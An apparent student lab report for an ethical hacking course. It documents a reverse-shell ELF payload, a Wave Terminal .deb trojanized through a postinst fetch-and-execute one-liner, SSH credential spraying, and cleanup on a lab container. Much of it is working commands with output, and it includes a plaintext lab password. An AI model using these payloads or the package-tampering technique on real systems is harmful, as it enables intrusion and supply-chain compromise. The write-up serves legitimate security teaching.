

<!-- ══════════════════════════════════════════════
     PHASE 1 – LAB SETUP
══════════════════════════════════════════════ -->
<h2 class="phase" id="phase1">Phase 1 — Lab Setup &amp; EasyTier VPN</h2>

<h3 class="sub">Premise</h3>
<p>
  The lab uses EasyTier to build a peer-to-peer overlay network between the Kali
  attack machine and the shared container fleet. Without VPN connectivity, payloads
  cannot call back and SSH sessions cannot reach the target. The goal of this phase
  is to verify the EasyTier service is running on Kali, confirm it has joined the
  <code>ws-03</code> network, and establish an SSH session to the container to
  validate reachability.
</p>

<div class="box box-blue">
  <strong>Network Map</strong>
  Kali VM: <code>192.168.77.60</code> &nbsp;|&nbsp;
  Target container ws-03: <code>192.168.77.50</code> &nbsp;|&nbsp;
  EasyTier relay: <code>tcp://108.181.196.156:20030</code>
</div>

<h3 class="sub">Commands Used</h3>

<pre><code><span class="cm"># Check if service is running</span>
systemctl status victoria-bychkov-easytier.service

<span class="cm"># Restart if needed</span>
sudo systemctl restart victoria-bychkov-easytier.service

<span class="cm"># Confirm peer connectivity – should show ws-03 at 192.168.77.50</span>
easytier-cli peer

<span class="cm"># SSH into target container</span>
ssh bthomas@192.168.77.50
<span class="cm"># Password: ChamplainPickles1</span></code></pre>

<div class="screenshot">EasyTier peer list showing ws-03 (192.168.77.50) connected and reachable</div>

<div class="box box-yellow">
  <strong>Troubleshooting Note</strong>
  The relay server was temporarily unreachable on first attempt, producing repeated
  <code>connect timeout</code> errors in <code>journalctl</code>. The service
  recovered on its own after a few minutes. DNS on Kali was also broken
  (<code>curl: (6) Could not resolve host</code>); fixed by writing
  <code>nameserver 8.8.8.8</code> to <code>/etc/resolv.conf</code> and locking
  it with <code>chattr +i</code>.
</div>

<hr>

<!-- ══════════════════════════════════════════════
     PHASE 2 – ELF BACKDOOR
══════════════════════════════════════════════ -->
<h2 class="phase" id="phase2">Phase 2 — ELF Backdoor (Lesson 2)</h2>

<h3 class="sub">Premise</h3>
<p>
  An ELF (Executable and Linkable Format) binary is the native executable type on
  Linux, equivalent to a PE <code>.exe</code> on Windows. <code>msfvenom</code>
  wraps a Meterpreter reverse-TCP payload inside an ELF binary. When the victim
  runs the binary, it connects back to the Metasploit handler on Kali and opens
  an interactive session. The binary was staged over HTTP and executed directly
  from <code>/dev/shm</code> (a tmpfs RAM filesystem), leaving no artifact on disk.
</p>

<h3 class="sub">Commands Used</h3>

<pre><code><span class="cm"># Generate ELF reverse-shell payload</span>
msfvenom -p linux/x64/meterpreter/reverse_tcp \
  LHOST=<span class="num">192.168.77.60</span> LPORT=<span class="num">4444</span> \
  -f elf -o ~/backdoor
<span class="cm"># Output: Payload size 130 bytes, Final ELF size 250 bytes</span>

<span class="cm"># Serve the binary over HTTP from Kali</span>
python3 -m http.server 4000

<span class="cm"># Start Metasploit handler on Kali</span>
msfconsole
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set LHOST <span class="num">192.168.77.60</span>
set LPORT <span class="num">4444</span>
exploit -j

<span class="cm"># On the target container – download and execute payload</span>
curl http://<span class="num">192.168.77.60</span>:4000/backdoor -o /dev/shm/backdoor
chmod +x /dev/shm/backdoor
/dev/shm/backdoor &amp;</code></pre>

<div class="screenshot">Meterpreter session opened – 192.168.77.60:4444 → 192.168.77.50 | shell: hostname returns ws-03</div>

<h3 class="sub">Enumeration Table</h3>
<div class="table-wrap">
<table>
  <thead>
    <tr>
      <th>Check</th>
      <th>Command</th>
      <th>Result</th>
      <th>Notes</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Hostname</td>
      <td><code>hostname</code></td>
      <td>ws-03</td>
      <td>Container name matches assigned target</td>
    </tr>
    <tr>
      <td>Current user</td>
      <td><code>whoami</code></td>
      <td>bthomas</td>
      <td>Standard user, no sudo rights</td>
    </tr>
    <tr>
      <td>User ID &amp; groups</td>
      <td><code>id</code></td>
      <td>uid=1002(bthomas) gid=1002(bthomas) groups=1002(bthomas),1010(lab)</td>
      <td>Member of <code>lab</code> group only</td>
    </tr>
    <tr>
      <td>OS / kernel</td>
      <td><code>uname -a</code></td>
      <td>Linux ws-03 6.x.x … x86_64 GNU/Linux</td>
      <td>Ubuntu-based container</td>
    </tr>
    <tr>
      <td>Network interfaces</td>
      <td><code>ip a</code></td>
      <td>eth0: 192.168.77.50</td>
      <td>Single interface on EasyTier subnet</td>
    </tr>
    <tr>
      <td>Sudo access</td>
      <td><code>sudo -l</code></td>
      <td><span class="no">NO</span></td>
      <td>bthomas is not in sudoers</td>
    </tr>
  </tbody>
</table>
</div>

<hr>

<!-- ══════════════════════════════════════════════
     PHASE 3 – .DEB BACKDOOR
══════════════════════════════════════════════ -->
<h2 class="phase" id="phase3">Phase 3 — .deb Package Backdoor (Lesson 3)</h2>

<h3 class="sub">Premise</h3>
<p>
  Debian packages support maintainer scripts that run automatically during
  installation. The <code>DEBIAN/postinst</code> script executes as root when
  <code>dpkg</code> unpacks a package. This phase tampers with a legitimate
  Wave Terminal <code>.deb</code> installer by appending a one-liner to
  <code>postinst</code> that fetches a base64-encoded Meterpreter payload from
  Kali, decodes it into <code>/dev/shm</code> (RAM only — no disk trace), makes
  it executable, and runs it in the background. When the victim installs the
  package with <code>sudo dpkg -i</code>, the callback fires as root.
</p>

<div class="box box-blue">
  <strong>Why /dev/shm?</strong>
  <code>/dev/shm</code> is a tmpfs mount backed entirely by RAM. Files written
  there are never flushed to disk, making them invisible to forensic disk
  imaging and standard AV scanners that watch filesystem writes.
</div>

<h3 class="sub">Commands Used</h3>

<pre><code><span class="cm">── On Kali ────────────────────────────────────────────────</span>

<span class="cm"># Generate fresh ELF payload</span>
msfvenom -p linux/x64/meterpreter/reverse_tcp \
  LHOST=<span class="num">192.168.77.60</span> LPORT=<span class="num">4444</span> \
  -f elf -o ~/backdoor

<span class="cm"># Base64-encode so it survives curl | pipe transfer</span>
base64 ~/backdoor > ~/y.b

<span class="cm"># Serve encoded payload</span>
python3 -m http.server 4000

<span class="cm"># Download and unpack the legitimate .deb</span>
<span class="cm"># (downloaded waveterm-linux-amd64-0.14.5.deb from GitHub releases)</span>
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5/

<span class="cm"># Append malicious one-liner to postinst</span>
echo 'curl --silent http://192.168.77.60:4000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 \
&' >> waveterm-linux-amd64-0.14.5/DEBIAN/postinst

<span class="cm"># Rebuild the tampered .deb</span>
dpkg-deb -b waveterm-linux-amd64-0.14.5/

<span class="cm"># Verify postinst contains the payload</span>
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb ~/verify/
tail -5 ~/verify/DEBIAN/postinst

<span class="cm"># Transfer backdoored .deb to container</span>
scp waveterm-linux-amd64-0.14.5.deb tcarpenter@<span class="num">192.168.77.50</span>:~

<span class="cm">── On target container (as tcarpenter) ────────────────────</span>

<span class="cm"># Clean any stale payload first</span>
sudo rm -f /dev/shm/runrun

<span class="cm"># Install the backdoored package (triggers postinst → callback)</span>
sudo dpkg -i ~/waveterm-linux-amd64-0.14.5.deb

<span class="cm">── Metasploit catches the session ─────────────────────────</span>
<span class="cm"># Meterpreter session opened: 192.168.77.60:4444 → 192.168.77.50</span>
sessions -i 1
shell
whoami   <span class="cm"># tcarpenter</span>
hostname <span class="cm"># ws-03</span>
id</code></pre>

<div class="screenshot">dpkg install output showing dependency warnings + Meterpreter session 2 opening in handler</div>
<div class="screenshot">shell: whoami → tcarpenter | hostname → ws-03 | id → uid=1001(tcarpenter) groups=27(sudo)</div>

<div class="box box-yellow">
  <strong>Key Troubleshooting Steps</strong>
  Initial install attempts failed to trigger the callback because: (1) HTTP server
  was started from the wrong directory causing 404s on <code>y.b</code>; (2) a
  stale <code>runrun</code> binary in <code>/dev/shm</code> from an earlier test
  was not cleaned before reinstall; (3) <code>bthomas</code> cannot run
  <code>sudo dpkg -i</code> — had to <code>su tcarpenter</code> or SCP and install
  as tcarpenter. All resolved by regenerating the payload, restarting the HTTP
  server from <code>~</code>, removing the stale binary, and reinstalling.
</div>

<hr>

**[Video](https://drive.google.com/drive/folders/18qx5f64R563HwRH7wI5FwdajZ2TPTIbA?q=sharedwith:public%20parent:18qx5f64R563HwRH7wI5FwdajZ2TPTIbA)**

<!-- ══════════════════════════════════════════════
     PHASE 4 – SSH CREDENTIAL REUSE
══════════════════════════════════════════════ -->
<h2 class="phase" id="phase4">Phase 4 — SSH Credential Reuse (Lesson 4)</h2>

<h3 class="sub">Premise</h3>
<p>
  Password reuse is one of the most common and effective attack paths on real
  networks. When a credential obtained from one system (through phishing, a data
  breach, or memory scraping) is reused on another, an attacker can pivot laterally
  without exploiting any vulnerability. Metasploit's <code>ssh_login</code>
  auxiliary module automates testing a credential set against an SSH endpoint.
  This phase simulates an attacker who has obtained the shared course password and
  sprays it across the lab fleet.
</p>

<h3 class="sub">Commands Used</h3>

<pre><code><span class="cm"># Load the ssh_login module</span>
use auxiliary/scanner/ssh/ssh_login
show options

<span class="cm"># Configure target and credentials</span>
set RHOSTS <span class="num">192.168.77.50</span>
set USERNAME tcarpenter
set PASSWORD ChamplainPickles1
set VERBOSE true

<span class="cm"># Run the module</span>
run
<span class="cm"># [+] Success: 'tcarpenter:ChamplainPickles1'</span>
<span class="cm"># [*] SSH session 1 opened 192.168.77.60:64129 → 192.168.77.50:22</span>

<span class="cm"># Interact with the session</span>
sessions -i 1
whoami   <span class="cm"># tcarpenter</span>
hostname <span class="cm"># ws-03</span>
id       <span class="cm"># uid=1001(tcarpenter) gid=1001(tcarpenter) groups=1001(tcarpenter),27(sudo)</span></code></pre>

<div class="screenshot">ssh_login module output: Success 'tcarpenter:ChamplainPickles1' | SSH session 1 opened 192.168.77.60 → 192.168.77.50:22</div>
<div class="screenshot">Session interaction: whoami → tcarpenter | hostname → ws-03 | id showing sudo group membership</div>

<hr>


Deliverable

<img width="807" height="207" alt="image" src="https://github.com/user-attachments/assets/dfa06061-f239-4fd2-baa9-2e24bbe7d629" />



<!-- ══════════════════════════════════════════════
     PHASE 5 – VERIFY & CLEAN UP
══════════════════════════════════════════════ -->
<h2 class="phase" id="phase5">Phase 5 — Verify &amp; Clean Up (Lesson 5)</h2>

<h3 class="sub">Premise</h3>
<p>
  The lab runs on a shared host used by all 25 students. Leaving payloads, running
  processes, or modified packages behind degrades the environment for everyone.
  Cleanup is a required step and also mirrors real red-team practice, where
  operators remove indicators of compromise before exiting a system.
</p>

<h3 class="sub">Commands Used</h3>

<pre><code><span class="cm">── Metasploit ──────────────────────────────────────────────</span>
sessions -K   <span class="cm"># Kill all active sessions</span>

<span class="cm">── On target container ─────────────────────────────────────</span>
<span class="cm"># Remove in-memory payload</span>
sudo rm -f /dev/shm/runrun

<span class="cm"># Remove backdoored package and uninstall waveterm</span>
sudo dpkg -r waveterm
rm ~/waveterm-linux-amd64-0.14.5.deb

<span class="cm">── On Kali ─────────────────────────────────────────────────</span>
<span class="cm"># Remove generated payload files</span>
rm ~/backdoor ~/y.b

<span class="cm"># Stop HTTP staging server</span>
sudo pkill -f "http.server 4000"</code></pre>

<div class="box box-green">
  <strong>Verification Checklist</strong>
  <ul style="margin-top:.4rem; padding-left:1.1rem;">
    <li><span class="yes">✓</span> <code>/dev/shm/runrun</code> removed from container</li>
    <li><span class="yes">✓</span> <code>waveterm</code> package removed via <code>dpkg -r</code></li>
    <li><span class="yes">✓</span> <code>waveterm-linux-amd64-0.14.5.deb</code> deleted from container home</li>
    <li><span class="yes">✓</span> <code>~/backdoor</code> and <code>~/y.b</code> deleted from Kali</li>
    <li><span class="yes">✓</span> HTTP server on port 4000 stopped</li>
    <li><span class="yes">✓</span> All Meterpreter and SSH sessions killed</li>
  </ul>
</div>

<hr>

<p style="color:var(--muted); font-size:.8rem; text-align:center; margin-top:2rem;">
  SEC-335 Ethical Hacking &amp; Penetration Testing &nbsp;·&nbsp; Victoria Bychkov &nbsp;·&nbsp; ws-03
</p>

</body>
</html>